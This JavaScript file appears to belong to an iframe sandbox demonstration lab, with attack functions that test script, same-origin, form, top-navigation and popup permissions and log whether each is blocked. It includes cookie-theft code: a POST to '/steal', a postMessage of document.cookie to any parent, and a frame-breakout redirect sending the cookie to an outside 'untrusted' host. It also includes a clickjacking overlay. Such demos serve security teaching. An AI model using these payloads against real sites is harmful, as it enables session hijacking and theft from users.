function log(msg) {
  const logPane = document.getElementById('log');
  logPane.textContent += msg + '\n';
}

// Basic Attacks
function stealCookie() {
  fetch('/steal', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ cookie: document.sessionid })
  }).then(() => log('[Steal Cookie] Sent!')).catch(e => log('[Steal Cookie] Error: ' + e));
}

function postMessageExfil() {
  window.parent.postMessage({ cookie: document.cookie }, '*');
  log('[postMessage] Sent to parent!');
}

function frameBreakout() {
  window.top.location = 'http://iframelabs.untrusted.com:4000/?cookie=' + encodeURIComponent(document.cookie);
  log('[Frame Breakout] Attempted redirect!');
}

function xhrWithCreds() {
  fetch('/steal', { method: 'POST', credentials: 'include', body: 'test' })
    .then(() => log('[XHR with Credentials] Sent!'))
    .catch(e => log('[XHR with Credentials] Error: ' + e));
}

function clickjacking() {
  // Loads a transparent overlay to simulate clickjacking
  const overlay = document.createElement('div');
  overlay.style.position = 'fixed';
  overlay.style.top = 0;
  overlay.style.left = 0;
  overlay.style.width = '100vw';
  overlay.style.height = '100vh';
  overlay.style.background = 'rgba(255,255,255,0.01)';
  overlay.style.zIndex = 9999;
  overlay.style.cursor = 'pointer';
  overlay.title = 'Clickjacking Overlay';
  overlay.onclick = (e) => {
    e.preventDefault();
    log('[Clickjacking] Overlay clicked!');
    document.body.removeChild(overlay);
  };
  document.body.appendChild(overlay);
  log('[Clickjacking] Overlay added. Click anywhere to trigger.');
}

function attackAllowScripts() {
  try {
    document.body.style.background = '#ffe4e1';
    log('Success: Script executed and DOM manipulated (background color changed).');
  } catch (e) {
    log('Blocked: Script execution is not allowed in this iframe.');
  }
}

function attackAllowSameOrigin() {
  try {
    const cookie = document.cookie;
    log('document.cookie for ' + window.location.origin + ': ' + (cookie ? cookie : '[No cookies set]'));
    localStorage.setItem('sandboxTest', '123');
    const lsValue = localStorage.getItem('sandboxTest');
    log('localStorage["sandboxTest"] for ' + window.location.origin + ': ' + (lsValue ? lsValue : '[No value]'));
  } catch (e) {
    log('Blocked: Same-origin access is not allowed in this iframe.');
  }
}

function attackAllowForms() {
  try {
    const form = document.createElement('form');
    form.method = 'POST';
    form.action = '/steal';
    form.innerHTML = '<input name="test" value="attack"><button type="submit">Submit</button>';
    document.body.appendChild(form);
    form.submit();
    log('Success: Form submitted from inside the iframe.');
  } catch (e) {
    log('Blocked: Form submission is not allowed in this iframe.');
  }
}

function attackAllowTopNavigation() {
  try {
    window.top.location = 'http://iframelabs.untrusted.com:4000/';
    log('Success: Navigated the top window (frame breakout attempted).');
  } catch (e) {
    log('Blocked: Top window navigation is not allowed in this iframe.');
  }
}

function attackAllowPopups() {
  try {
    const popup = window.open('http://iframelabs.untrusted.com:4000/', '_blank');
    if (popup) {
      log('Success: Popup window opened from the iframe.');
    } else {
      log('Blocked: Popup was blocked by the browser.');
    }
  } catch (e) {
    log('Blocked: Popups are not allowed in this iframe.');
  }
}

function attackAllowPopupsEscape() {
  try {
    const popup = window.open('http://iframelabs.untrusted.com:4000/', '_blank');
    if (popup) {
      try {
        popup.document.write('<h1>This popup was opened by an iframe and is not sandboxed. An attacker could use this window for malicious purposes.</h1>');
        log('Success: Popup opened and was not sandboxed (escaped sandbox).');
      } catch (e) {
        log('Blocked: Popup is still sandboxed and cannot be manipulated.');
      }
    } else {
      log('Blocked: Popup was blocked by the browser.');
    }
  } catch (e) {
    log('Blocked: Popups to escape sandbox are not allowed in this iframe.');
  }
}

window.addEventListener('DOMContentLoaded', () => {
  document.getElementById('attack-allow-scripts').onclick = attackAllowScripts;
  document.getElementById('attack-allow-same-origin').onclick = attackAllowSameOrigin;
  document.getElementById('attack-allow-forms').onclick = attackAllowForms;
  document.getElementById('attack-allow-top-navigation').onclick = attackAllowTopNavigation;
  document.getElementById('attack-allow-popups').onclick = attackAllowPopups;
  document.getElementById('attack-allow-popups-to-escape-sandbox').onclick = attackAllowPopupsEscape;
  log('[Attacker] Ready.');
});